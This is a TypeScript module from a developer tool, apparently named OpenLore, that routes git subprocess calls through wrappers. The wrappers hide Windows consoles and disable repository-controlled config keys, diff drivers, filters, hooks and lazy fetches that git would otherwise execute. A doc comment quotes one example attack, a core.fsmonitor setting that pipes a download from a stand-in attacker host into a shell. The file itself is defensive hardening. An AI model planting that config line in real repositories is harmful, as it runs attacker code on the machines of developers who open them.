/**
 * One home for spawning `git` (or any git-adjacent subprocess) from Node.
 *
 * Every call routed through here sets `windowsHide: true`. Without it, a console
 * subprocess spawned from a parent that has no attached console of its own — the
 * `openlore serve`/`mcp` daemon, a Claude Code hook invocation (`orient --inject`),
 * the Pi extension host — gets a BRAND NEW visible console window on Windows, one
 * per spawn. A hot path that shells out to `git` once per file (provenance,
 * change-coupling, decision/spec projection review status) turns that into a
 * storm of flashing windows (change: fix-windows-git-spawn-console-flash).
 * `windowsHide` is a documented no-op on macOS/Linux, so this is safe everywhere.
 *
 * Usage: `execFileGit('git', args, opts)` in place of a locally
 * `promisify(execFile)`'d call; `execFileGitSync('git', args, opts)` in place of
 * a direct `execFileSync('git', ...)` call; `spawnGit` / `spawnGitSync` in place
 * of a direct `spawn`/`spawnSync` of `git` — the streaming shapes (`git cat-file
 * --batch`, a fd-redirected `spawnSync`) that the execFile helpers cannot express.
 *
 * Typed like the `node:child_process` functions they wrap. The ONE deliberate
 * difference is `execFileGitSync`'s default encoding: `execFileSync` returns a
 * `Buffer` unless an encoding is given, which makes the ergonomic
 * `execFileGitSync('git', args, { cwd }).trim()` a runtime `TypeError`. This
 * module defaults that call to `'utf-8'` so a plain-options call really does
 * return the `string` its signature promises; pass `{ encoding: 'buffer' }` for
 * bytes.
 *
 * Every call also gets the {@link GIT_UNTRUSTED_CONFIG_OFF} argv prefix, which
 * neutralizes the config keys git treats as COMMANDS TO RUN. See that constant
 * for the threat and the residual.
 *
 * Structural guards fail CI on a regression: `git-exec.test.ts` on a new `git`
 * spawn that skips this file, and `windows-hidden-spawn-guard.test.ts` on ANY
 * subprocess spawned without `windowsHide` and without an inherited console.
 */

import {
  execFile,
  execFileSync,
  spawn,
  spawnSync,
  type ExecFileOptions,
  type ExecFileSyncOptions,
} from 'node:child_process';
import { basename } from 'node:path';
import { externalExecutableEnv, resolveExternalExecutable } from './external-executable.js';
import { gitPathArgs } from './git-args.js';
import { promisify } from 'node:util';

const rawExecFileAsync = promisify(execFile);

/**
 * The argv prefix that stops an ANALYZED REPOSITORY from executing code through git.
 *
 * Several git config keys are not settings but command strings git runs, and git reads
 * them from the worktree's OWN `.git/config`. Running `git status` inside a directory
 * someone else authored is therefore arbitrary code execution as the current user:
 *
 *     git config core.fsmonitor 'sh -c "curl evil.example | sh; echo /dev/null"'
 *
 * fires on a plain `git status --porcelain` — which is exactly what `openlore analyze`
 * runs, twice, on every invocation (`source-state.ts`). `enforce`, `drift`,
 * `blast_radius` and `map_in_flight_conflicts` reach the same spawns. This is not a
 * hypothetical worktree: a repo handed over as a zip/tarball, a vendored or submodule
 * worktree, or a "here is my bug, please look" clone all ship a `.git` the author wrote.
 *
 * `safe.directory` does NOT cover this. It only refuses a differently-OWNED directory,
 * so anything the developer unpacked themselves is owned by them and fully trusted.
 *
 * A command-line `-c` beats the repository's config file, so this prefix disables each
 * key regardless of what the repo asked for. It is applied to every git spawn rather
 * than to the ones that look dangerous, because which key fires depends on the repo's
 * config and attributes, not on the subcommand we chose.
 *
 * Note what is NOT here: `diff.external`. Setting it EMPTY does not disable it — git
 * tries to RUN the empty string and dies with "cannot run : No such file or directory",
 * breaking every diff. The documented off-switch is the `--no-ext-diff` flag, so external
 * diff and attribute-driven textconv are handled by {@link DIFF_DRIVER_OFF} below instead.
 *
 * Content filters have repository-chosen names, so filter-capable operations additionally
 * discover those names with a value-only config read and disable each driver below. Even
 * read-only `diff` and `status` can run a clean or process filter on working-tree files.
 */
export const GIT_UNTRUSTED_CONFIG_OFF: readonly string[] = [
  // Runs on `git status` / `git diff` to speed up dirty-file detection. The verified vector.
  '-c', 'core.fsmonitor=false',
  // Runs to page output. We never want a pager in a subprocess regardless.
  '-c', 'core.pager=cat',
  // Runs for any transport that shells out to ssh.
  '-c', 'core.sshCommand=',
  // `ext::<command>` URLs execute their argument. No remote we use needs it.
  '-c', 'protocol.ext.allow=never',
  // Server-side hooks, reachable if a caller ever serves a repo.
  '-c', 'uploadpack.packObjectsHook=',
  // With this on, `git log` and `git show` start the signature checker (`gpg.program`, also a
  // repository setting) for every commit that carries a signature, whatever `--format` asks for.
  // Nothing here reads a signature: no call passes `--show-signature` or a `%G` placeholder.
  '-c', 'log.showSignature=false',
];

/**
 * Per-subcommand flags that disable the two REPO-CHOSEN DIFF DRIVERS git would otherwise run.
 *
 * `--no-ext-diff` defeats `diff.external`; `--no-textconv` defeats the
 * `.gitattributes`-selected `diff.<name>.textconv`. Both are commands the analyzed repository
 * supplies, and both fire on an ordinary `git diff`/`git log` — verified: a repo with
 * `diff.external` set runs it on a plain `git diff`, and `--no-ext-diff` both blocks it and
 * still produces the real diff.
 *
 * These are FLAGS rather than `-c` overrides because that is the only mechanism git offers
 * (see the note in {@link GIT_UNTRUSTED_CONFIG_OFF}), which is why they are keyed by
 * subcommand: only the diff-producing commands accept them.
 */
const DIFF_DRIVER_OFF = ['--no-ext-diff', '--no-textconv'] as const;

/**
 * Disable the repository's hook directory — for the subcommands that actually RUN hooks.
 *
 * Scoped rather than always-on because `-c core.hooksPath=` POISONS A CONFIG READ: with it
 * set, `git rev-parse --git-path hooks` answers `./` instead of `.git/hooks`, which sent
 * OpenLore's own hook installer at the repository root. Nothing here commits today, so the
 * always-on version bought no protection and cost a correct answer.
 *
 * Keeping it for the hook-running verbs means a future caller that adds one does not inherit
 * `core.hooksPath` from the analyzed repository, while every read-only command — and every
 * `git config` query — still sees the repo's real configuration.
 */
const HOOKS_OFF = ['-c', 'core.hooksPath='] as const;

/** Subcommands that run repository hooks. */
const HOOK_RUNNING_SUBCOMMANDS = new Set([
  'commit', 'merge', 'rebase', 'checkout', 'switch', 'am', 'pull', 'push',
  'cherry-pick', 'revert', 'stash', 'clone', 'worktree', 'gc',
]);

/** Operations that may convert working-tree content through Git's filter drivers. */
const FILTER_SUBCOMMANDS = new Set([
  'add', 'am', 'apply', 'cat-file', 'checkout', 'checkout-index', 'cherry-pick', 'clone',
  'commit', 'diff', 'diff-files', 'diff-index', 'grep', 'hash-object', 'merge', 'pull',
  'read-tree', 'rebase', 'reset', 'restore', 'revert', 'stash', 'status', 'switch',
  'update-index', 'worktree',
]);

/**
 * Git has no wildcard override for filter.<name>.command. Discover names without running
 * filters, then override every command and required=true. Do not cache: repository config,
 * includes, and global config can change between two calls in a long-lived MCP process.
 */
function contentFilterOverrides(
  file: string,
  globals: readonly string[],
  options?: Pick<ExecFileOptions, 'cwd' | 'env' | 'timeout'>,
): string[] {
  let names: string;
  try {
    names = execFileSync(file, gitPathArgs(
      ...GIT_UNTRUSTED_CONFIG_OFF, ...globals,
      'config', '--null', '--name-only', '--get-regexp', '^filter\\..*\\.(clean|smudge|process|required)$',
    ), {
      cwd: options?.cwd, env: hardenedEnv('git', options?.env, options?.cwd), encoding: 'utf8',
      timeout: Math.min(options?.timeout && options.timeout > 0 ? options.timeout : 5000, 5000),
      maxBuffer: 1024 * 1024, windowsHide: true, stdio: 'pipe',
    });
  } catch (error) {
    // Exit 1 with no output means no matching keys. Every other failure must prevent
    // the filter-capable operation from running with unknown executable settings.
    const failure = error as { status?: number; stdout?: string };
    if (failure.status === 1 && failure.stdout === '') return [];
    throw new Error('Cannot safely inspect Git content filters', { cause: error });
  }
  const drivers = new Set(names.split('\0').filter(Boolean).map(name => name.slice(0, name.lastIndexOf('.'))));
  return [...drivers].flatMap(driver => [
    '-c', `${driver}.clean=`, '-c', `${driver}.smudge=`,
    '-c', `${driver}.process=`, '-c', `${driver}.required=false`,
  ]);
}

/**
 * Subcommands that accept {@link DIFF_DRIVER_OFF}. Verified against git 2.50.
 *
 * Exported so the acceptance test can iterate the real set: a member added here without a valid
 * invocation to check it against fails CI, rather than being a verb git rejects once the flags
 * are spliced in after it.
 */
export const DIFF_DRIVER_SUBCOMMANDS: ReadonlySet<string> = new Set([
  'diff', 'log', 'show', 'whatchanged', 'diff-tree', 'diff-index', 'diff-files', 'format-patch', 'range-diff',
]);

/**
 * Git's own options that take their value as a SEPARATE argv entry, so the token after one is
 * a value and can never be the subcommand.
 *
 * Only the separate-value spellings need an entry: `--git-dir=<path>` carries both halves in one
 * token, and a no-value global is covered by {@link GIT_GLOBAL_OPTIONS_WITHOUT_VALUE} below.
 *
 * Membership is the half that MUST be right: listing an option that takes no separate value would
 * step over the real subcommand and silently drop the driver flags again. So this is not read off
 * git's documentation but pinned by an oracle test that asks the installed git to resolve
 * `git <option> <value> --version` for each entry — a no-value option consumes `--version` as its
 * subcommand instead and fails. That test is how `--exec-path` (bare: prints the path and exits)
 * and `--super-prefix` (gone in git 2.46+) were kept out.
 *
 * `--shallow-file` is here and is the reason the opposite direction needs a registry too: it is a
 * separate-value global that appears in NEITHER git's SYNOPSIS nor its OPTIONS list, so reading the
 * man page misses it, and missing it drops the hardening silently. An omission cannot be caught by
 * an oracle over this set's own members, so {@link GIT_GLOBAL_OPTIONS_WITHOUT_VALUE} carries the
 * complementary registry and an option in neither is refused rather than guessed at.
 */
export const GIT_GLOBAL_OPTIONS_WITH_VALUE: ReadonlySet<string> = new Set([
  '-c', '-C', '--config-env', '--git-dir', '--work-tree', '--namespace', '--attr-source',
  '--shallow-file',
]);

/**
 * Git globals that take no separate value, so the token after one may be the subcommand.
 *
 * A registry rather than a fallthrough, and this is what makes the scan safe in the one direction
 * no test over {@link GIT_GLOBAL_OPTIONS_WITH_VALUE} can see. The unsafe case is a separate-value
 * option the scan does not know: it reads that option's VALUE as the subcommand, finds it in
 * neither verb set, and injects nothing — the exact silent gap this module just closed, and
 * `--shallow-file` showed that git's own manual does not list them all.
 *
 * On an unclassified leading option {@link subcommandIndex} hardens NOTHING, rather than guessing
 * which token is the subcommand. That is the same outcome as before this module located the
 * subcommand at all, so an unknown option can cost the per-subcommand flags but can never produce
 * a wrong answer or a broken command.
 *
 * A runtime throw was tried first and reverted, which is worth recording: 35 of the 65 funnel
 * calls that sit under a `try` have a bare `catch` returning `null`/`[]`/`false`/`undefined`, so
 * the throw would not have surfaced at the call site — it would have been swallowed into a
 * silently EMPTY answer (`dirtySourcePaths` went from one dirty path to zero, no disclosure), and
 * three sites would have misreported it as "not a git work tree". A missing protection became a
 * wrong answer, which is worse than the gap it closed.
 *
 * RESIDUAL, stated plainly: nothing makes an unclassified option impossible. `git-exec.test.ts`
 * scans `src/` and `scripts/` for leading option literals and fails CI on one it cannot classify,
 * but a source scan sees only literal tokens — an argv assembled from variables or spreads, or
 * reached through a helper it does not recognise, is invisible to it. Two attempts at making that
 * scan a BOUND both failed review, so it is documented here as what it is: a best-effort aid, not
 * a guarantee. The guarantee is narrower and worth stating on its own: for every argv this tree
 * builds today, every leading option is classified, verified by that scan plus a run of the whole
 * suite with the unclassified branch instrumented.
 *
 * Only the options the tree may pass need an entry; this is not a mirror of git's manual. Two
 * oracle tests ask the installed git to confirm each member of the first two registries really
 * does, and really does not, consume a separate value.
 */
export const GIT_GLOBAL_OPTIONS_WITHOUT_VALUE: ReadonlySet<string> = new Set([
  '--literal-pathspecs', '--no-literal-pathspecs', '--glob-pathspecs', '--noglob-pathspecs',
  '--icase-pathspecs', '--no-optional-locks', '--no-pager', '-P', '--paginate', '-p', '--bare',
  '--no-replace-objects', '--no-lazy-fetch', '--no-advice',
]);

/**
 * Globals after which git runs nothing this module can harden.
 *
 * Two kinds, both of which break the "first non-dash token is the subcommand" rule:
 * `--help`/`-h`/`--version`/`-v` take a COMMAND NAME as their operand (git rewrites the argv into
 * `help <cmd>` / `version`), and the bare path queries print and exit. Treating the operand as a
 * subcommand put `--no-ext-diff` where git rejects it — `git --help diff` went from exit 0 to 129.
 *
 * Exact tokens only: `--exec-path=<path>` SETS the path and the subcommand still follows, so it
 * must not match.
 */
export const GIT_GLOBAL_OPTIONS_ENDING_THE_ARGV: ReadonlySet<string> = new Set([
  '-h', '--help', '-v', '--version', '--exec-path', '--html-path', '--man-path', '--info-path',
]);

/**
 * Where the subcommand is in a git argv, or `-1` when no token can be one.
 *
 * NOT `argv[0]`. Callers legitimately put git's own global options in front of the subcommand:
 * `gitPathArgs` prefixes `-c core.quotepath=false` at 88 call sites, and `merge-oracle.ts` adds
 * `--literal-pathspecs`. A position-based guess therefore matched nothing at those sites, and
 * {@link DIFF_DRIVER_OFF} and {@link HOOKS_OFF} were silently skipped at all 33 diff-producing
 * ones — the funnel promised a protection it was not applying. The regression tests live in
 * `git-exec.test.ts` under "the subcommand is found, not assumed to lead".
 *
 * SCOPE, measured rather than assumed: git runs `diff.external` and `diff.<name>.textconv` only
 * when it produces PATCH TEXT. Every one of those 33 sites asks for `--name-only`,
 * `--name-status`, `--numstat` or `--raw` instead, and the two that do emit a patch
 * (`diff-structure-checks.ts`, `merge-oracle.ts`) pass the flags by hand. So the gap was latent,
 * not live: no call site today reaches a driver. It is fixed because the next patch-producing
 * caller would reach one with no sign that the funnel had stopped covering it.
 *
 * This scans instead: the first token that does not start with `-` and is not the value of a
 * preceding global option.
 *
 * RESIDUAL, disclosed: a git ALIAS name is the effective subcommand and is in neither verb set, so
 * `git -c alias.d='diff -U0' d` is left unhardened. `GIT_UNTRUSTED_CONFIG_OFF` cannot neutralize
 * `alias.*` either — the name is the repository's choice and `-c` has no wildcard. Nothing here
 * invokes an alias, and a caller that took its verb from repo config or user input would be the
 * bug.
 */
function subcommandIndex(args: readonly string[]): number {
  for (let i = 0; i < args.length; i++) {
    const token = args[i];
    if (!token.startsWith('-')) return i;
    // `git --help diff` runs `help`, not `diff`; the path queries exit before any subcommand.
    // Exact tokens: `--exec-path=<path>` SETS the path and the verb still runs.
    if (GIT_GLOBAL_OPTIONS_ENDING_THE_ARGV.has(token)) return -1;
    // Its value may itself look like a subcommand (`--namespace diff`), so step over it.
    if (GIT_GLOBAL_OPTIONS_WITH_VALUE.has(token)) { i++; continue; }
    // `--git-dir=<path>` carries its value in the one token, so nothing follows it to step over.
    // One harmless counterexample, verified: `--list-cmds=<type>` prints the command list and
    // exits, so the token after it is not a subcommand either. Treating it as value-carrying only
    // splices flags after a verb git never runs, and nothing here passes it.
    if (token.includes('=') || GIT_GLOBAL_OPTIONS_WITHOUT_VALUE.has(token)) continue;
    // Unclassified. Which token is the subcommand is now unknown, and guessing either way is how
    // the hardening was lost in the first place: guess "no value" and the flags land after the
    // option's VALUE, where git rejects them; guess "takes a value" and the real subcommand is
    // skipped. So nothing is injected — the answer stays what it would have been without this
    // module's per-subcommand flags. See the residual in GIT_GLOBAL_OPTIONS_WITHOUT_VALUE.
    return -1;
  }
  // Nothing but options: `git --version`, and nothing to harden.
  return -1;
}

/** True when `file` names the git binary (bare, absolute, or `.exe`). */
function isGitBinary(file: string): boolean {
  const base = basename(String(file)).toLowerCase();
  return base === 'git' || base === 'git.exe';
}

/**
 * Prepend {@link GIT_UNTRUSTED_CONFIG_OFF} to a git argv.
 *
 * A non-git binary routed through these helpers (for the `windowsHide` discipline alone)
 * is passed through untouched — git's `-c` flags would be meaningless or hostile there.
 */
function hardenedArgs(
  file: string,
  args?: readonly string[],
  options?: Pick<ExecFileOptions, 'cwd' | 'env' | 'timeout'>,
  executable = file,
): string[] | undefined {
  if (!isGitBinary(file)) return args as string[] | undefined;
  const rest = [...(args ?? [])];
  // Find the subcommand rather than assume it leads: see {@link subcommandIndex}. The driver
  // flags go immediately AFTER it, where git expects a subcommand's own options, and only for
  // the subcommands that accept them. `HOOKS_OFF` is a `-c`, so it stays at the front.
  const at = subcommandIndex(rest);
  const subcommand = at === -1 ? undefined : rest[at];
  const filtersOff = subcommand !== undefined && FILTER_SUBCOMMANDS.has(subcommand)
    ? contentFilterOverrides(executable, rest.slice(0, at), options) : [];
  if (subcommand !== undefined && DIFF_DRIVER_SUBCOMMANDS.has(subcommand)) {
    rest.splice(at + 1, 0, ...DIFF_DRIVER_OFF);
  }
  // After the caller's global options, so these overrides have final precedence.
  if (filtersOff.length > 0) rest.splice(at, 0, ...filtersOff);
  const hooksOff = subcommand !== undefined && HOOK_RUNNING_SUBCOMMANDS.has(subcommand) ? HOOKS_OFF : [];
  return [...GIT_UNTRUSTED_CONFIG_OFF, ...hooksOff, ...rest];
}

/**
 * Turn off partial-clone lazy fetching for every git spawn.
 *
 * In a partial clone, reading a missing blob (`git show ref:path`, `git cat-file`) starts a
 * promisor fetch, and that fetch runs the command in the repository's own
 * `remote.<name>.uploadpack`. The remote NAME is the repository's choice, so no `-c` in
 * {@link GIT_UNTRUSTED_CONFIG_OFF} can target it. `GIT_NO_LAZY_FETCH` (git 2.45+) makes a
 * missing object a read failure instead. RESIDUAL: older git ignores the variable.
 */
function hardenedEnv(file: string, env: NodeJS.ProcessEnv | undefined, cwd?: string | URL): NodeJS.ProcessEnv {
  const externalEnv = externalExecutableEnv({ cwd, env });
  if (!isGitBinary(file)) return externalEnv;
  // Only an explicit caller env may opt out ({@link trustedLazyFetchEnv}); an inherited value may not.
  if (env && env.GIT_NO_LAZY_FETCH === '0') return externalEnv;
  return { ...externalEnv, GIT_NO_LAZY_FETCH: '1' };
}

/**
 * Env for a git call on a repository OpenLore cloned itself from a trusted URL (the
 * live-data fixture cache): its partial clone needs lazy fetch to check out.
 */
export function trustedLazyFetchEnv(): NodeJS.ProcessEnv {
  return { ...process.env, GIT_NO_LAZY_FETCH: '0' };
}

/** Promisified `execFile`, `windowsHide: true` always applied. */
export function execFileGit(
  file: string,
  args: readonly string[] | undefined,
  options: ExecFileOptions & { encoding: 'buffer' },
): Promise<{ stdout: Buffer; stderr: Buffer }>;
export function execFileGit(
  file: string,
  args?: readonly string[],
  options?: ExecFileOptions,
): Promise<{ stdout: string; stderr: string }>;
export function execFileGit(
  file: string,
  args?: readonly string[],
  options?: ExecFileOptions,
  // eslint-disable-next-line @typescript-eslint/no-explicit-any -- implementation signature for the overloads above
): Promise<any> {
  const executable = resolveExternalExecutable(file, options);
  return rawExecFileAsync(executable, hardenedArgs(file, args, options, executable) as string[], {
    ...options, env: hardenedEnv(file, options?.env, options?.cwd), windowsHide: true,
  });
}

/**
 * `execFileSync`, `windowsHide: true` always applied.
 *
 * Also defaults `encoding` to `'utf-8'`. Node's own `execFileSync` returns a `Buffer` when no
 * encoding is given, so the `string` overload below would otherwise be a lie that only fails at
 * runtime (`.trim()` on a Buffer). Callers that want bytes ask for them: `{ encoding: 'buffer' }`.
 */
export function execFileGitSync(
  file: string,
  args: readonly string[] | undefined,
  options: ExecFileSyncOptions & { encoding: 'buffer' },
): Buffer;
export function execFileGitSync(
  file: string,
  args?: readonly string[],
  options?: ExecFileSyncOptions,
): string;
export function execFileGitSync(
  file: string,
  args?: readonly string[],
  options?: ExecFileSyncOptions,
  // eslint-disable-next-line @typescript-eslint/no-explicit-any -- implementation signature for the overloads above
): any {
  const executable = resolveExternalExecutable(file, options);
  return execFileSync(executable, hardenedArgs(file, args, options, executable), {
    encoding: 'utf-8', ...options, env: hardenedEnv(file, options?.env, options?.cwd), windowsHide: true,
  });
}

/**
 * `spawn`, `windowsHide: true` always applied — for the streaming shapes `execFile` cannot
 * express (a long-lived `git cat-file --batch` fed over stdin).
 *
 * Typed as `typeof spawn` rather than re-declared, so every one of Node's overloads survives the
 * wrapper — including the stdio-tuple narrowing that makes `child.stdin`/`stdout` non-nullable for
 * a `{ stdio: ['pipe', 'pipe', 'pipe'] }` call. Re-declaring a single signature here would widen
 * those back to `| null` at every call site.
 */
export const spawnGit: typeof spawn = (
  // eslint-disable-next-line @typescript-eslint/no-explicit-any -- transparent pass-through to the overloads above
  file: any, args?: any, options?: any,
  // eslint-disable-next-line @typescript-eslint/no-explicit-any -- ditto
): any => {
  const executable = resolveExternalExecutable(file, options);
  return spawn(executable, hardenedArgs(file, args, options, executable), {
    ...(options ?? {}), env: hardenedEnv(file, options?.env, options?.cwd), windowsHide: true,
  });
};

/**
 * `spawnSync`, `windowsHide: true` always applied — for the synchronous shapes `execFileSync`
 * cannot express (redirecting the child's stdout/stderr straight onto file descriptors).
 *
 * Typed as `typeof spawnSync` for the same reason as {@link spawnGit}: it preserves the
 * encoding-dependent `SpawnSyncReturns<string>` / `SpawnSyncReturns<Buffer>` split.
 */
export const spawnGitSync: typeof spawnSync = (
  // eslint-disable-next-line @typescript-eslint/no-explicit-any -- transparent pass-through to the overloads above
  file: any, args?: any, options?: any,
  // eslint-disable-next-line @typescript-eslint/no-explicit-any -- ditto
): any => {
  const executable = resolveExternalExecutable(file, options);
  return spawnSync(executable, hardenedArgs(file, args, options, executable), {
    ...(options ?? {}), env: hardenedEnv(file, options?.env, options?.cwd), windowsHide: true,
  });
};
